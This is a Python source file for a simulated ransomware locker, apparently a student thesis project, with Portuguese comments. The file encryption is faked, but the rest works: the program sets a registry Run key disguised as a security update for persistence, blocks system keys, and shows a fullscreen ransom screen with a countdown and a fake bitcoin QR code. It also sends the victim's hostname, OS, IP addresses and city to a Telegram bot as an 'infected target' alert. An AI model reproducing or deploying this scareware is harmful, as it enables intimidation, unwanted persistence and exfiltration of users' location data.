import tkinter as tk
from tkinter import messagebox, ttk
import random
from datetime import datetime
import qrcode
from PIL import ImageTk, Image
from pynput import keyboard
import threading
import requests
import socket
import platform
import sys
import os
import winreg as reg

# ===================== CONFIGURAÇÕES GLOBAIS (DEFINA AQUI) =====================
SENHA_CORRETA = "tcc2026"
TEMPO_TOTAL = 4 * 24 * 60 * 60      # 4 dias
EXTENSAO_FAKE = ".locked"           # <--- ESSA É A VARIÁVEL QUE FALTAVA
ENDERECO_CRIPTO_FAKE = "FAKE-BTC-TCC-2026-"
NOME_NO_REGISTRO = "SegurancaSistemaUpdate"
TOKEN_BOT = "SEU_TOKEN_AQUI"        # Insira seu token do Telegram
CHAT_ID = "SEU_CHAT_ID_AQUI"        # Insira seu ID do Telegram

# ===================== FUNÇÕES DE SISTEMA =====================

def configurar_persistencia():
    try:
        caminho_exe = os.path.realpath(sys.executable)
        chave = reg.OpenKey(reg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, reg.KEY_SET_VALUE)
        reg.SetValueEx(chave, NOME_NO_REGISTRO, 0, reg.REG_SZ, caminho_exe)
        reg.CloseKey(chave)
    except:
        pass

def remover_persistencia():
    try:
        chave = reg.OpenKey(reg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, reg.KEY_ALL_ACCESS)
        reg.DeleteValue(chave, NOME_NO_REGISTRO)
        reg.CloseKey(chave)
    except:
        pass

def coletar_infos():
    ip_local = socket.gethostbyname(socket.gethostname())
    os_full = f"{platform.system()} {platform.release()} (Build: {platform.version()})"
    
    ext_ip, cidade = "N/A", "N/A"
    try:
        res = requests.get('https://ipapi.co/json/', timeout=5).json()
        ext_ip = res.get('ip', 'N/A')
        cidade = f"{res.get('city')}, {res.get('country_name')}"
    except:
        pass

    return (
        "🚨 ALVO INFECTADO 🚨\n\n"
        f"💻 Host: {socket.gethostname()}\n"
        f"🖥️ SO: {os_full}\n"
        f"📍 IP Local: {ip_local}\n"
        f"🌐 IP Externo: {ext_ip}\n"
        f"🌍 Local: {cidade}"
    )

def enviar_telegram(mensagem):
    try:
        url = f"https://api.telegram.org/bot{TOKEN_BOT}/sendMessage"
        requests.post(url, data={"chat_id": CHAT_ID, "text": mensagem}, timeout=10)
    except:
        pass

# ===================== BLOQUEIO DE TECLADO =====================
def bloqueador_teclado():
    def on_press(key):
        bloquear = [keyboard.Key.cmd, keyboard.Key.cmd_l, keyboard.Key.cmd_r,
                    keyboard.Key.alt, keyboard.Key.alt_l, keyboard.Key.alt_r,
                    keyboard.Key.tab, keyboard.Key.esc, keyboard.Key.f4]
        if key in bloquear: return False 
    with keyboard.Listener(on_press=on_press, suppress=True) as listener:
        listener.join()

# ===================== INTERFACE GRÁFICA ========================
class RansomwareFinal:
    def __init__(self, root):
        self.root = root
        self.root.attributes("-fullscreen", True, "-topmost", True)
        self.root.config(bg="#8B0000")
        self.root.bind("<Shift-F12>", lambda e: self.root.destroy())
        
        self.tempo = TEMPO_TOTAL
        self.montar_ui()
        
        # Iniciar processos em background
        threading.Thread(target=bloqueador_teclado, daemon=True).start()
        threading.Thread(target=configurar_persistencia, daemon=True).start()
        threading.Thread(target=lambda: enviar_telegram(coletar_infos()), daemon=True).start()
        
        self.atualizar_sistema()

    def montar_ui(self):
        main = tk.Frame(self.root, bg="white")
        main.pack(fill="both", expand=True, padx=20, pady=20)

        esq = tk.Frame(main, bg="#8B0000", width=420)
        esq.pack(side="left", fill="y")
        tk.Label(esq, text="🔒", bg="#8B0000", fg="white", font=("Arial", 80)).pack(pady=40)
        self.lbl_timer = tk.Label(esq, text="00:00:00:00", bg="#B22222", fg="white", font=("Consolas", 22, "bold"))
        self.lbl_timer.pack(pady=10)
        self.bar = ttk.Progressbar(esq, orient="horizontal", length=300, mode="determinate")
        self.bar.pack(pady=40)

        dir = tk.Frame(main, bg="white")
        dir.pack(side="right", fill="both", expand=True, padx=40)
        tk.Label(dir, text="Ooops, your files are encrypted!", bg="white", fg="#8B0000", font=("Arial", 30, "bold")).pack(anchor="w", pady=20)
        
        self.log = tk.Listbox(dir, font=("Consolas", 10), bg="black", fg="lime", height=10)
        self.log.pack(fill="x", pady=10)

        qr_data = qrcode.make(ENDERECO_CRIPTO_FAKE).resize((150, 150))
        self.img_qr = ImageTk.PhotoImage(qr_data)
        tk.Label(dir, image=self.img_qr, bg="white").pack(anchor="w")

        ent_btc = tk.Entry(dir, font=("Consolas", 10), width=60)
        ent_btc.insert(0, ENDERECO_CRIPTO_FAKE); ent_btc.config(state="readonly")
        ent_btc.pack(anchor="w", pady=5)

        self.ent_pass = tk.Entry(dir, show="*", font=("Arial", 20), width=20)
        self.ent_pass.pack(anchor="w", pady=10)
        tk.Button(dir, text="Decrypt Now", bg="#8B0000", fg="white", font=("Arial", 16, "bold"), 
                  command=self.finalizar, width=15).pack(anchor="w")

    def finalizar(self):
        if self.ent_pass.get() == SENHA_CORRETA:
            remover_persistencia()
            enviar_telegram(f"✅ Alvo {socket.gethostname()} DESBLOQUEADO.")
            messagebox.showinfo("TCC", "Files Decrypted!")
            self.root.destroy()
        else:
            messagebox.showerror("Error", "Invalid Key")

    def atualizar_sistema(self):
        # Aqui o Python procura por EXTENSAO_FAKE no escopo global
        d = self.tempo // 86400; h = (self.tempo % 86400) // 3600
        m = (self.tempo % 3600) // 60; s = self.tempo % 60
        self.lbl_timer.config(text=f"{d:02}d {h:02}:{m:02}:{s:02}")
        
        if random.random() > 0.8:
            fake_name = f"doc_{random.randint(100,999)}{EXTENSAO_FAKE}"
            self.log.insert(tk.END, f"Locked: {fake_name}")
            self.log.yview(tk.END)
            if self.bar['value'] < 100: self.bar['value'] += 1.5
            
        if self.tempo > 0:
            self.tempo -= 1
            self.root.after(1000, self.atualizar_sistema)

if __name__ == "__main__":
    root = tk.Tk()
    app = RansomwareFinal(root)
    root.mainloop()